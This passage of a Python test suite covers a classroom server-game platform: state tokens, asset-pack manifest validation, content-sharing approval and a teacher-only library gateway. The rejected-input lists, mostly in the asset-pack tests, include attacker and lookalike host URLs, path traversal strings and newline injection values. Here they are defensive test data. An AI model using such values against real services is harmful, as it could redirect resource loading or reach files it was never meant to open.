        self.assertIsNone(authorized["state"])
        # persists_data false: still off.
        off = self._state_room(self._v1_publish("5.0.0", {"storage": {"persists_data": False}}))
        self.assertEqual(off["storage"], {"persists_data": False, "backup_supported": False})
        self.assertIsNone(self._v1_enter(self.student)[1]["state"])
        # persists_data true: key is <install id>__<class>, token verifies for that key only.
        first = self._state_room(self._v1_publish("5.1.0", {"storage": {"persists_data": True}}))
        self.assertEqual(first["storage"], {"persists_data": True, "backup_supported": False})
        state = self._v1_enter(self.student)[1]["state"]
        self.assertEqual(state["key"], self.install_id + "__" + self.class_id)
        claims = verify_state_token(self.session_secret, state["token"], state["key"])
        self.assertEqual((claims["install_id"], claims["class_id"], claims["owner_id"], claims["game_id"]),
                         (self.install_id, self.class_id, self.teacher_author["id"], "quiz-battle-srv"))
        with self.assertRaises(IdentityError):
            verify_state_token(self.session_secret, state["token"], self.install_id + "__other_class")
        # A new version keeps the install id, so the saved state carries over.
        second = self._state_room(self._v1_publish("5.2.0", {"storage": {"persists_data": True}}))
        self.assertEqual(second["id"], first["id"])
        self.assertNotEqual(second["version"], first["version"])
        self.assertEqual(self._v1_enter(self.teacher_author)[1]["state"]["key"], state["key"])
        # Neither the token nor anything else in the answer carries a game ticket.
        self.assertNotIn(".", state["key"])

    def test_contract_v1_switch_off_responses_unchanged(self):
        os.environ[ENABLED_ENV_VAR] = "0"
        for call, args in ((self.service.authorize_gateway, ({"session_id": "a" * 32, "session": "x"},)),
                           (self.service.issue_game_session_ticket, (self.student, "quiz-battle-srv", {"class_id": self.class_id}))):
            with self.assertRaises(IdentityError) as error:
                call(*args)
            self.assertEqual(error.exception.code, "SERVER_GAMES_DISABLED")
        # Inspection of a pre-v1 package returns the same manifest document as before.
        inspected = inspect_server_package(make_zip(valid_server_package_files()))
        self.assertTrue(inspected["valid"], inspected["reasons"])
        self.assertNotIn("ui", inspected["manifest"])
        self.assertNotIn("identity", inspected["manifest"]["permissions"])

    # ------------------------------------------------------------------
    # GAME-V5 asset packs
    # ------------------------------------------------------------------
    ASSET_BASE = "https://storage.googleapis.com/synthetic-asset-bucket"

    def test_asset_packs_manifest_shape(self):
        pack = {"id": "eduworld-library", "version": "2026.11.20"}
        good = [[pack], [pack, {"id": "ab", "version": "v1_0-rc.2"}],
                [{"id": "p" + str(n) + "x", "version": "1"} for n in range(4)]]
        for value in good:
            with self.subTest(good=value):
                valid, reasons, _ = validate_server_manifest(valid_server_manifest({"asset_packs": value}))
                self.assertTrue(valid, reasons)
                self.assertEqual(normalize_server_manifest(valid_server_manifest({"asset_packs": value}))["asset_packs"],
                                 [{"id": item["id"], "version": item["version"]} for item in value])
        bad = ["eduworld-library", {"id": "eduworld-library", "version": "1"}, [pack] * 2,
               [{**pack, "base": "https://attacker.invalid"}], [{"id": "eduworld-library"}],
               [{"id": "p" + str(n) + "x", "version": "1"} for n in range(5)],
               [{"id": "Eduworld", "version": "1"}], [{"id": "e", "version": "1"}], [{"id": "-ab", "version": "1"}],
               [{"id": "a" * 42, "version": "1"}], [{"id": "eduworld-library", "version": "1/../2"}],
               [{"id": "eduworld-library", "version": ".."}], [{"id": "eduworld-library", "version": "v" * 33}],
               [{"id": "eduworld-library", "version": ""}], [{"id": "eduworld-library", "version": 2}],
               [{"id": "eduworld-library", "version": "1\n"}], [{"id": "eduworld-library\n", "version": "1"}],
               [{"id": "edu library", "version": "1"}], [{"id": "eduworld", "version": "1\"<"}], ["eduworld"], [None]]
        for value in bad:
            with self.subTest(bad=value):
                valid, reasons, _ = validate_server_manifest(valid_server_manifest({"asset_packs": value}))
                self.assertFalse(valid)
                self.assertTrue(any("asset_packs" in r or "자료 묶음" in r for r in reasons), reasons)

    def test_asset_packs_absent_or_empty_keep_normalized_manifest_and_hash(self):
        def digest(document):
            return hashlib.sha256(json.dumps(document, sort_keys=True).encode("utf-8")).hexdigest()
        before = normalize_server_manifest(valid_server_manifest())
        for extra in ({}, {"asset_packs": []}, {"asset_packs": None}):
            with self.subTest(extra=extra):
                manifest = valid_server_manifest(extra)
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertTrue(valid, reasons)
                normalized = normalize_server_manifest(manifest)
                self.assertNotIn("asset_packs", normalized)
                self.assertEqual(normalized, before)
                self.assertEqual(digest(normalized), digest(before))
        inspected = inspect_server_package(make_zip(valid_server_package_files({"asset_packs": []})))
        self.assertTrue(inspected["valid"], inspected["reasons"])
        self.assertNotIn("asset_packs", inspected["manifest"])

    def test_asset_pack_setting_checks(self):
        from cloud.server_game_package import parse_asset_pack_config, load_asset_pack_config
        good = {"eduworld-library": {"base": self.ASSET_BASE, "versions": ["2026.11.20", "v2"]}}
        self.assertEqual(parse_asset_pack_config(good),
                         {"eduworld-library": {"base": self.ASSET_BASE, "versions": ("2026.11.20", "v2")}})
        ignored = {
            "other-host": "https://storage.example.com/synthetic-asset-bucket",
            "plain-http": "http://storage.googleapis.com/synthetic-asset-bucket",
            "trailing-slash": self.ASSET_BASE + "/",
            "query": self.ASSET_BASE + "?x=1",
            "fragment": self.ASSET_BASE + "#x",
            "sub-path": self.ASSET_BASE + "/packs",
            "user-info": "https://user@storage.googleapis.com/synthetic-asset-bucket",
            "port": "https://storage.googleapis.com:443/synthetic-asset-bucket",
            "no-bucket": "https://storage.googleapis.com/",
            "upper-bucket": "https://storage.googleapis.com/Synthetic",
            "newline": self.ASSET_BASE + "\n",
            "lookalike": "https://storage.googleapis.com.attacker.invalid/synthetic",
        }
        for pack_id, base in ignored.items():
            with self.subTest(base=base):
                self.assertEqual(parse_asset_pack_config({pack_id: {"base": base, "versions": ["1"]}}), {})
        for entry in ({"base": self.ASSET_BASE}, {"base": self.ASSET_BASE, "versions": []},
                      {"base": self.ASSET_BASE, "versions": "1"}, {"base": self.ASSET_BASE, "versions": ["1", "../x"]},
                      {"versions": ["1"]}, "x", None):
            with self.subTest(entry=entry):
                self.assertEqual(parse_asset_pack_config({"eduworld-library": entry}), {})
        # A bad entry drops only itself; a bad id is ignored; a non-object setting means none.
        mixed = parse_asset_pack_config({**good, "BAD ID": good["eduworld-library"],
                                         "plain-http": {"base": "http://storage.googleapis.com/b-b", "versions": ["1"]}})
        self.assertEqual(list(mixed), ["eduworld-library"])
        for value in (None, [], "x", 3):
            self.assertEqual(parse_asset_pack_config(value), {})
        # The committed file approves the EduWorld library, versions 1-4, in its public bucket
        # (docs/game-modules/runbooks/eduworld-asset-pack.md), and it passes the rules above.
        committed = {"eduworld-library": {"base": "https://storage.googleapis.com/schoolclassscorecheck-eduworld-assets",
                                          "versions": ["1", "2", "3", "4"]}}
        with open(os.path.join(os.path.dirname(__file__), "..", "cloud", "asset_packs.json"), encoding="utf-8") as handle:
            self.assertEqual(json.load(handle), committed)
        expected = {"eduworld-library": {"base": committed["eduworld-library"]["base"], "versions": ("1", "2", "3", "4")}}
        self.assertEqual(load_asset_pack_config(), expected)

    def _asset_room(self, submission_id):
        self.deploy_and_finish(submission_id)
        self.service.install_server_game(self.teacher_author, submission_id)
        installed = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update({"runtime_snapshot": {
            key: installed.get(key) for key in (
                "id", "runtime_type", "owner_id", "source_module_id", "submission_id", "version", "image_digest",
                "service_name", "cloud_run_url", "endpoints", "permissions", "identity", "ui", "storage",
                "asset_packs")}})
        return installed

    def test_asset_packs_need_the_server_setting_at_approval_and_resolve_at_run_time(self):
        from cloud.server_game_package import parse_asset_pack_config
        packs = [{"id": "eduworld-library", "version": "2026.11.20"}, {"id": "sound-pack", "version": "3"}]
        submission_id = self._v1_publish("6.0.0", {"asset_packs": packs})
        detail = self.service.get_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(detail["manifest"]["asset_packs"], packs)
        # Not in the setting (empty, other version, one of two missing): approval refused, status unchanged.
        partial = {"eduworld-library": {"base": self.ASSET_BASE, "versions": ["2026.11.20"]}}
        for setting in ({}, {"eduworld-library": {"base": self.ASSET_BASE, "versions": ["2026.11.19"]},
                             "sound-pack": {"base": self.ASSET_BASE, "versions": ["3"]}}, partial):
            with self.subTest(setting=setting):
                self.service.asset_pack_config = parse_asset_pack_config(setting)
                with self.assertRaises(IdentityError) as error:
                    self.service.approve_submission(self.teacher_reviewer, submission_id)
                self.assertEqual(error.exception.status, 409)
                self.assertEqual(error.exception.code, "SERVER_GAME_ASSET_PACK_UNKNOWN")
                self.assertIn("자료 묶음", str(error.exception))
                self.assertEqual(self.service._load_submission(submission_id)[1]["status"], "built")
        other_base = "https://storage.googleapis.com/synthetic-sound-bucket"
        self.service.asset_pack_config = parse_asset_pack_config({
            **partial, "sound-pack": {"base": other_base, "versions": ["1", "3"]}})
        approved = self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(approved["approval"]["permissions"]["asset_packs"], packs)
        installed = self._asset_room(submission_id)
        self.assertEqual(installed["asset_packs"], packs)
        snapshot = self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).get().to_dict()["runtime_snapshot"]
        self.assertEqual(snapshot["asset_packs"], packs)
        self.assertNotIn("storage.googleapis.com", json.dumps(installed))
        session, authorized = self._v1_enter(self.student)
        resolved = [{**packs[0], "base": self.ASSET_BASE}, {**packs[1], "base": other_base}]
        self.assertEqual(session["asset_packs"], resolved)
        self.assertEqual(authorized["asset_packs"], resolved)
        # The setting drops one pack: the room still opens, the answers leave that pack out.
        self.service.asset_pack_config = parse_asset_pack_config(partial)
        session, authorized = self._v1_enter(self.student)
        self.assertEqual(session["asset_packs"], resolved[:1])
        self.assertEqual(authorized["asset_packs"], resolved[:1])
        again = self.service.authorize_gateway({"session_id": session["session_id"], "session": session["session"]})
        self.assertEqual(again["asset_packs"], resolved[:1])
        # A version removed from the setting is dropped too; a broken snapshot entry is ignored.
        self.service.asset_pack_config = parse_asset_pack_config(
            {"eduworld-library": {"base": self.ASSET_BASE, "versions": ["2026.11.21"]}})
        self.assertEqual(self._v1_enter(self.student)[1]["asset_packs"], [])
        self.assertEqual(self.service._runtime_asset_packs({"asset_packs": [
            {"id": "eduworld-library", "version": "2026.11.21", "base": "https://attacker.invalid"},
            {"id": "eduworld-library", "version": "2026.11.21"}, "x", None, {"id": "../x", "version": "1"}]}),
            [{"id": "eduworld-library", "version": "2026.11.21", "base": self.ASSET_BASE}])

    def test_asset_packs_absent_leave_approval_and_entry_as_before(self):
        submission_id = self._v1_publish("6.1.0", {})
        approved = self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(approved["approval"]["permissions"]["asset_packs"], [])
        installed = self._asset_room(submission_id)
        self.assertEqual(installed["asset_packs"], [])
        session, authorized = self._v1_enter(self.student)
        self.assertEqual(session["asset_packs"], [])
        self.assertEqual(authorized["asset_packs"], [])
        # A room opened before GAME-V5 (no asset_packs in its snapshot) gets none.
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update(
            {"runtime_snapshot": self.runtime_snapshot})
        self.assertEqual(self._v1_enter(self.student)[1]["asset_packs"], [])

    def test_asset_pack_file_ships_with_the_api_image(self):
        root = os.path.join(os.path.dirname(__file__), "..")
        from scripts.firebase_deploy import SOURCE_FILES
        ignore = open(os.path.join(root, ".dockerignore"), encoding="utf-8").read().splitlines()
        for name in ("cloud/asset_packs.json", "cloud/server_game_assets.js", "cloud/server_game_library.js"):
            self.assertIn(name, SOURCE_FILES)
            self.assertIn("!" + name, ignore)

    # ------------------------------------------------------------------
    # GAME-S2 content sharing through the gateway
    # ------------------------------------------------------------------
    def test_content_sharing_manifest_shape(self):
        good = [["question_set"], ["lesson", "question_set"], ["ab", "x9", "a_b_c", "q" + "z" * 30]]
        for value in good:
            with self.subTest(good=value):
                manifest = valid_server_manifest({"permissions": {"content_sharing": value}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertTrue(valid, reasons)
                self.assertEqual(normalize_server_manifest(manifest)["permissions"]["content_sharing"], value)
        bad = ["question_set", {"question_set": True}, ["Question_set"], ["QUESTION"], ["q"], ["1set"], ["_set"],
               ["set-1"], ["a" * 32], ["a", "b"], ["ab", "cd", "ef", "gh", "ij"], ["lesson", "lesson"], [1], [None],
               ["lesson\n"], [" lesson"], [["lesson"]], True, 3]
        for value in bad:
            with self.subTest(bad=value):
                manifest = valid_server_manifest({"permissions": {"content_sharing": value}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("content_sharing" in r or "자료 종류" in r for r in reasons), reasons)
                # Even if it slipped through, normalization never carries it.
                self.assertNotIn("content_sharing", normalize_server_manifest(manifest)["permissions"])

    def test_content_sharing_absent_or_empty_keep_normalized_manifest_and_hash(self):
        def digest(document):
            return hashlib.sha256(json.dumps(document, sort_keys=True).encode("utf-8")).hexdigest()
        base_permissions = valid_server_manifest()["permissions"]
        before = normalize_server_manifest(valid_server_manifest())
        for extra in ({}, {"content_sharing": []}, {"content_sharing": None}):
            with self.subTest(extra=extra):
                manifest = valid_server_manifest({"permissions": {**base_permissions, **extra}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertTrue(valid, reasons)
                normalized = normalize_server_manifest(manifest)
                self.assertNotIn("content_sharing", normalized["permissions"])
                self.assertEqual(normalized, before)
                self.assertEqual(digest(normalized), digest(before))
        inspected = inspect_server_package(make_zip(valid_server_package_files(
            {"permissions": {**base_permissions, "content_sharing": []}})))
        self.assertTrue(inspected["valid"], inspected["reasons"])
        self.assertNotIn("content_sharing", inspected["manifest"]["permissions"])

    def _sharing_room(self, submission_id):
        self.deploy_and_finish(submission_id)
        self.service.install_server_game(self.teacher_author, submission_id)
        installed = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        # The same keys GameService copies when a room opens (cloud/game_service_rooms.py).
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update({"runtime_snapshot": {
            key: installed.get(key) for key in (
                "id", "runtime_type", "owner_id", "source_module_id", "submission_id", "version", "image_digest",
                "service_name", "cloud_run_url", "endpoints", "permissions", "identity", "ui", "storage",
                "asset_packs", "content_sharing")}})
        return installed

    def test_room_snapshot_copies_content_sharing(self):
        source = (Path(__file__).resolve().parents[1] / "cloud" / "game_service_rooms.py").read_text(encoding="utf-8")
        start = source.index("runtime_snapshot = {key: current_module.get(key) for key in (")
        self.assertIn('"asset_packs", "content_sharing")}', source[start:start + 400])

    def test_content_sharing_is_approved_only_for_operator_submissions(self):
        kinds = ["question_set", "lesson"]
        submission_id = self._v1_publish("7.0.0", {"permissions": {"content_sharing": kinds}})
        detail = self.service.get_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(detail["manifest"]["permissions"]["content_sharing"], kinds)
        for owner in (None, "", "   ", "someone-else", 7):
            with self.subTest(operator=owner):
                self._set_operator(owner)
                with self.assertRaises(IdentityError) as error:
                    self.service.approve_submission(self.teacher_reviewer, submission_id)
                self.assertEqual(error.exception.status, 409)
                self.assertEqual(error.exception.code, "SERVER_GAME_CONTENT_SHARING_OPERATOR_ONLY")
                self.assertIn("운영자", str(error.exception))
                self.assertEqual(self.service._load_submission(submission_id)[1]["status"], "built")
        self.db.collection("gamePlatform").document("builtinProducts").delete()
        with self.assertRaises(IdentityError) as error:
            self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(error.exception.code, "SERVER_GAME_CONTENT_SHARING_OPERATOR_ONLY")
        # A submission without an owner is never the operator's, even when the operator is set.
        self._set_operator(self.teacher_author["id"])
        ref = self.db.collection(SUBMISSION_COLLECTION).document(submission_id)
        record = ref.get().to_dict()
        ref.set({key: value for key, value in record.items() if key != "owner_id"})
        with self.assertRaises(IdentityError) as error:
            self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(error.exception.code, "SERVER_GAME_CONTENT_SHARING_OPERATOR_ONLY")
        ref.set(record)

        approved = self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(approved["approval"]["permissions"]["content_sharing"], kinds)
        installed = self._sharing_room(submission_id)
        self.assertEqual(installed["content_sharing"], kinds)
        snapshot = self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).get().to_dict()["runtime_snapshot"]
        self.assertEqual(snapshot["content_sharing"], kinds)

    def _sharing_game(self, kinds=("question_set", "lesson"), version="7.1.0"):
        self._set_operator(self.teacher_author["id"])
        submission_id = self._v1_publish(version, {"permissions": {"content_sharing": list(kinds)}})
        self.service.approve_submission(self.teacher_reviewer, submission_id)
        self._sharing_room(submission_id)
        return submission_id

    def test_content_sharing_in_run_answers_for_teachers_only_and_double_checked(self):
        submission_id = self._sharing_game()
        session, authorized = self._v1_enter(self.teacher_author)
        self.assertEqual(session["content_sharing"], ["question_set", "lesson"])
        self.assertEqual(authorized["content_sharing"], ["question_set", "lesson"])
        self.assertNotIn("content_sharing", authorized["context"])
        session, authorized = self._v1_enter(self.student)
        self.assertEqual((session["content_sharing"], authorized["content_sharing"]), ([], []))
        # The approval record loses a kind: the answers lose it too, although the room still lists it.
        source_ref = self.db.collection(SUBMISSION_COLLECTION).document(submission_id)
        approval = source_ref.get().to_dict()["approval"]
        source_ref.update({"approval": {**approval, "permissions": {**approval["permissions"],
                                                                    "content_sharing": ["question_set"]}}})
        session, authorized = self._v1_enter(self.teacher_author)
        self.assertEqual((session["content_sharing"], authorized["content_sharing"]), (["question_set"], ["question_set"]))
        # A manifest edited after approval or a room snapshot that claims more never adds a kind.
        source_ref.update({"manifest": {**source_ref.get().to_dict()["manifest"],
                                        "permissions": {"content_sharing": ["question_set", "lesson", "map"]}}})
        room_ref = self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id)
        snapshot = room_ref.get().to_dict()["runtime_snapshot"]
        room_ref.update({"runtime_snapshot": {**snapshot, "content_sharing": ["question_set", "lesson", "map"]}})
        self.assertEqual(self._v1_enter(self.teacher_author)[1]["content_sharing"], ["question_set"])
        # The approval record drops sharing altogether, or the room predates it: nothing.
        source_ref.update({"approval": {**approval, "permissions": {
            key: value for key, value in approval["permissions"].items() if key != "content_sharing"}}})
        self.assertEqual(self._v1_enter(self.teacher_author)[1]["content_sharing"], [])
        source_ref.update({"approval": approval})
        room_ref.update({"runtime_snapshot": {key: value for key, value in snapshot.items() if key != "content_sharing"}})
        self.assertEqual(self._v1_enter(self.teacher_author)[1]["content_sharing"], [])

    def test_content_sharing_absent_leaves_approval_and_entry_as_before(self):
        self._set_operator("someone-else")
        submission_id = self._v1_publish("7.2.0", {})
        approved = self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertNotIn("content_sharing", approved["approval"]["permissions"])
        installed = self._sharing_room(submission_id)
        self.assertEqual(installed["content_sharing"], [])
        for actor in (self.teacher_author, self.student):
            session, authorized = self._v1_enter(actor)
            self.assertEqual((session["content_sharing"], authorized["content_sharing"]), ([], []))
        # The fixture room predates GAME-S2.
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update(
            {"runtime_snapshot": self.runtime_snapshot})
        self.assertEqual(self._v1_enter(self.teacher_author)[1]["content_sharing"], [])

    class _Shares:
        """Records what the gateway route hands to the GAME-S1 service."""

        def __init__(self):
            self.calls = []
            self.rows = {}
            self.error = None

        def _record(self, name, *args):
            self.calls.append((name,) + args)
            if self.error:
                raise self.error

        def publish(self, actor, payload):
            self._record("publish", actor, payload)
            return {"id": "f" * 64, "status": "published"}

        def list(self, actor, query):
            self._record("list", actor, query)
            return {"items": list(self.rows.values()), "next_cursor": None}

        def mine(self, actor, query):
            self._record("mine", actor, query)
            return {"items": list(self.rows.values())}

        def get(self, actor, share_id, purpose=""):
            self._record("get", actor, share_id, purpose)
            return dict(self.rows[share_id])

        def withdraw(self, actor, payload):
            self._record("withdraw", actor, payload)
            return {"id": payload["id"], "status": "withdrawn"}

        def report(self, actor, share_id, payload):
            self._record("report", actor, share_id, payload)
            return {"id": "r" * 64, "status": "open", "already_reported": False}

    def _library(self, session, op, args=None, shares=None):
        payload = {"session_id": session["session_id"], "session": session["session"], "op": op}
        if args is not None:
            payload["args"] = args
        return self.service.library_gateway(payload, lambda: shares)

    def _library_error(self, *args, **kwargs):
        with self.assertRaises(IdentityError) as error:
            self._library(*args, **kwargs)
        return error.exception.status, error.exception.code

    def _seed_share(self, share_id, game_id, kind):
        self.db.collection("gameContentShares").document(share_id).set(
            {"id": share_id, "game_id": game_id, "kind": kind, "status": "published", "owner_id": "teacher_other"})
        return {"id": share_id, "game_id": game_id, "kind": kind, "title": "합성 자료"}

    def test_library_route_pins_the_session_teacher_and_game(self):
        self._sharing_game()
        self.db.collection("teachers").document(self.teacher_author["id"]).set({"name": "김선생\n"})
        shares = self._Shares()
        session, _ = self._v1_enter(self.teacher_author)
        result = self._library(session, "publish", {
            "game_id": "other-game", "kind": "question_set", "title": "덧셈", "data": {"q": 1},
            "rights_confirmed": True, "privacy_reviewed": True, "reviewer_id": "x", "owner_id": "teacher_park",
            "author_name": "가짜 이름"}, shares)
        self.assertEqual(result["status"], "published")
        name, actor, payload = shares.calls[-1]
        self.assertEqual(name, "publish")
        self.assertEqual(actor, {"id": self.teacher_author["id"], "role": "teacher", "name": "김선생"})
        self.assertEqual(payload, {"kind": "question_set", "title": "덧셈", "data": {"q": 1},
                                   "rights_confirmed": True, "privacy_reviewed": True,
                                   "game_id": "quiz-battle-srv"})
        # list and mine: the game id is replaced, other games and kinds are filtered out.
        mine = self._seed_share("a" * 64, "quiz-battle-srv", "question_set")
        shares.rows = {"a" * 64: mine, "b" * 64: self._seed_share("b" * 64, "other-game", "question_set"),
                       "c" * 64: self._seed_share("c" * 64, "quiz-battle-srv", "map")}
        listed = self._library(session, "list", {"game_id": "other-game", "q": "덧셈", "owner_id": "x"}, shares)
        self.assertEqual(listed["items"], [mine])
        self.assertEqual(shares.calls[-1][2], {"q": "덧셈", "game_id": "quiz-battle-srv"})
        self._library(session, "list", {"kind": "lesson"}, shares)
        self.assertEqual(shares.calls[-1][2], {"game_id": "quiz-battle-srv", "kind": "lesson"})
        self.assertEqual(self._library(session, "mine", {"game_id": "other-game"}, shares)["items"], [mine])
        self.assertEqual(shares.calls[-1][2], {"game_id": "quiz-battle-srv"})
        # get / withdraw / report work only on this game's shares of an allowed kind.
        self.assertEqual(self._library(session, "get", {"id": "a" * 64, "purpose": "import"}, shares)["id"], "a" * 64)
        self.assertEqual(shares.calls[-1][2:], ("a" * 64, "import"))
        count = len(shares.calls)
        for share_id in ("b" * 64, "c" * 64, "d" * 64, "../x", None, 7):
            for op, args in (("get", {"id": share_id}), ("withdraw", {"id": share_id}),
                             ("report", {"id": share_id, "reason": "x"})):
                with self.subTest(op=op, share_id=share_id):
                    self.assertEqual(self._library_error(session, op, args, shares),
                                     (404, "GAME_CONTENT_SHARE_NOT_FOUND"))
        self.assertEqual(len(shares.calls), count)
        self.assertEqual(self._library(session, "withdraw", {"id": "a" * 64}, shares)["status"], "withdrawn")
        self.assertEqual(shares.calls[-1][2], {"id": "a" * 64})
        self._library(session, "report", {"id": "a" * 64, "reason": "부적절", "extra": 1}, shares)
        self.assertEqual(shares.calls[-1][2:], ("a" * 64, {"reason": "부적절"}))
        # The answer of get is checked again: a share of another game is never handed over.
        shares.rows["a" * 64] = {**mine, "game_id": "other-game"}
        self.assertEqual(self._library_error(session, "get", {"id": "a" * 64}, shares),
                         (404, "GAME_CONTENT_SHARE_NOT_FOUND"))

    def test_library_route_refusals(self):
        submission_id = self._sharing_game(kinds=("question_set",))
        shares = self._Shares()
        session, _ = self._v1_enter(self.teacher_author)
        # Kinds outside the approved list.
        self.assertEqual(self._library_error(session, "publish", {"kind": "lesson", "title": "x"}, shares),
                         (403, "GAME_CONTENT_SHARING_NOT_ALLOWED"))
        self.assertEqual(self._library_error(session, "publish", {"title": "x"}, shares),
                         (403, "GAME_CONTENT_SHARING_NOT_ALLOWED"))
        self.assertEqual(self._library_error(session, "list", {"kind": "lesson"}, shares),
                         (403, "GAME_CONTENT_SHARING_NOT_ALLOWED"))
        self.assertEqual(shares.calls, [])
        # One approved kind: a list without a kind asks for that kind.
        self._library(session, "list", None, shares)
        self.assertEqual(shares.calls[-1][2], {"game_id": "quiz-battle-srv", "kind": "question_set"})
        # Unknown op and malformed args.
        for op, args in (("delete", {}), ("LIST", {}), (None, {}), ("list", []), ("list", "x")):
            with self.subTest(op=op, args=args):
                self.assertEqual(self._library_error(session, op, args, shares), (400, "INVALID_REQUEST"))
        for bad in (None, [], "x"):
            with self.assertRaises(IdentityError) as error:
                self.service.library_gateway(bad, lambda: shares)
            self.assertEqual(error.exception.status, 400)
        # S1 errors pass through unchanged; anything else becomes one fixed message.
        shares.error = IdentityError("게임 자료는 하루 50개까지 올릴 수 있습니다.", 429, "GAME_CONTENT_DAILY_PUBLISH_LIMIT")
        self.assertEqual(self._library_error(session, "publish", {"kind": "question_set"}, shares),
                         (429, "GAME_CONTENT_DAILY_PUBLISH_LIMIT"))
        shares.error = RuntimeError("projects/secret/path uid_123")
        with self.assertRaises(IdentityError) as error:
            self._library(session, "mine", {}, shares)
        self.assertEqual((error.exception.status, error.exception.code), (503, "GAME_CONTENT_SHARE_UNAVAILABLE"))
        self.assertNotIn("secret", str(error.exception))
        shares.error = None
        # Students: 403 for every op, before anything else is looked at.
        student, _ = self._v1_enter(self.student)
        for op in ("list", "get", "publish", "withdraw", "mine", "report"):
            self.assertEqual(self._library_error(student, op, {"kind": "question_set", "id": "a" * 64}, shares),
                             (403, "TEACHER_REQUIRED"))
        # A wrong session value, an expired session, a closed room, the switch off: as authorize.
        self.assertEqual(self._library_error({**session, "session": "x" * 43}, "mine", {}, shares),
                         (401, "GAME_SESSION_INVALID"))
        for bad_id in ("A" * 32, "a" * 31, 7, None):
            self.assertEqual(self._library_error({**session, "session_id": bad_id}, "mine", {}, shares),
                             (401, "GAME_SESSION_INVALID"))
        session_ref = self.db.collection("serverGameSessions").document(session["session_id"])
        record = session_ref.get().to_dict()
        session_ref.update({"expires_at": int(time.time()) - 1})
        self.assertEqual(self._library_error(session, "mine", {}, shares), (401, "GAME_SESSION_INVALID"))
        session_ref.set(record)
        room_ref = self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id)
        room_ref.update({"status": "closed"})
        self.assertEqual(self._library_error(session, "mine", {}, shares), (403, "GAME_ROOM_CLOSED"))
        room_ref.update({"status": "running"})
        os.environ[ENABLED_ENV_VAR] = "0"
        self.assertEqual(self._library_error(session, "mine", {}, shares), (403, "SERVER_GAMES_DISABLED"))
        os.environ[ENABLED_ENV_VAR] = "1"
        # The approval record no longer lists a kind: the game has no sharing (404, as the gateway).
        source_ref = self.db.collection(SUBMISSION_COLLECTION).document(submission_id)
        approval = source_ref.get().to_dict()["approval"]
        source_ref.update({"approval": {**approval, "permissions": {**approval["permissions"], "content_sharing": []}}})
        self.assertEqual(self._library_error(session, "mine", {}, shares), (404, "NOT_FOUND"))
        source_ref.update({"approval": approval})
        # Revoked game: as authorize.
        source_ref.update({"status": "revoked"})
        self.assertEqual(self._library_error(session, "mine", {}, shares), (403, "GAME_REVOKED"))
        source_ref.update({"status": "deployed"})
        self.assertEqual(self._library(session, "mine", {}, shares)["items"], [])

    def test_library_route_without_content_sharing_is_not_found(self):
        self._set_operator("someone-else")
        submission_id = self._v1_publish("7.3.0", {})
        self.service.approve_submission(self.teacher_reviewer, submission_id)
        self._sharing_room(submission_id)
        shares = self._Shares()
        session, _ = self._v1_enter(self.teacher_author)
        for op in ("list", "publish", "mine"):
            self.assertEqual(self._library_error(session, op, {"kind": "question_set"}, shares), (404, "NOT_FOUND"))
        self.assertEqual(shares.calls, [])

    def test_library_route_allows_sixty_requests_a_minute_per_session(self):
        self._sharing_game(kinds=("question_set",))
        shares = self._Shares()
        clock = {"now": 1000.0}
        self.service._library_clock = lambda: clock["now"]
        session, _ = self._v1_enter(self.teacher_author)
        other, _ = self._v1_enter(self.teacher_author)
        for _ in range(60):
            self._library(session, "mine", {}, shares)
        self.assertEqual(self._library_error(session, "mine", {}, shares), (429, "GAME_CONTENT_RATE_LIMITED"))
        # Another session has its own window; a refused request is not counted.
        self._library(other, "mine", {}, shares)
        clock["now"] += 59.9
        self.assertEqual(self._library_error(session, "mine", {}, shares), (429, "GAME_CONTENT_RATE_LIMITED"))
        clock["now"] += 0.1
        self._library(session, "mine", {}, shares)
        self.assertEqual(len(shares.calls), 62)

    def test_internal_library_route(self):
        from http.client import HTTPConnection
        import threading
        from cloud.api_server import ThreadingHTTPServer, handler_for
        from cloud.config import Settings
        from cloud.service_container import CloudServices
        received = []

        class Stub:
            def library_gateway(self, payload, shares_provider):
                received.append((payload, shares_provider))
                if payload.get("op") == "report":
                    raise IdentityError("신고 사유는 1~500자로 입력해 주세요.", 400, "INVALID_REPORT_REASON")
                return {"items": [], "next_cursor": None}

        stub = Stub()
        with patch.object(CloudServices, "server_game", lambda _self: stub), \
                patch.dict(os.environ, {"THINKGROW_ENGINE_BRIDGE_SECRET": "b" * 40}):
            settings = Settings.load({})
            server = ThreadingHTTPServer(("127.0.0.1", 0), handler_for(settings))
            worker = threading.Thread(target=server.serve_forever, daemon=True)
            worker.start()
            self.addCleanup(lambda: (server.shutdown(), server.server_close(), worker.join(timeout=5)))

            def post(body, auth=True, method="POST", claimed_length=None):
                raw = body if isinstance(body, bytes) else json.dumps(body).encode()
                headers = {"Content-Type": "application/json", "Content-Length": str(claimed_length or len(raw))}
                if auth:
                    headers["Authorization"] = "Bearer " + "b" * 40
                connection = HTTPConnection("127.0.0.1", server.server_address[1], timeout=30)
                try:
                    connection.request(method, "/internal/server-games/library", body=raw, headers=headers)
                    response = connection.getresponse()
                    data = response.read()
                    return response.status, (json.loads(data) if data else None)
                finally:
                    connection.close()

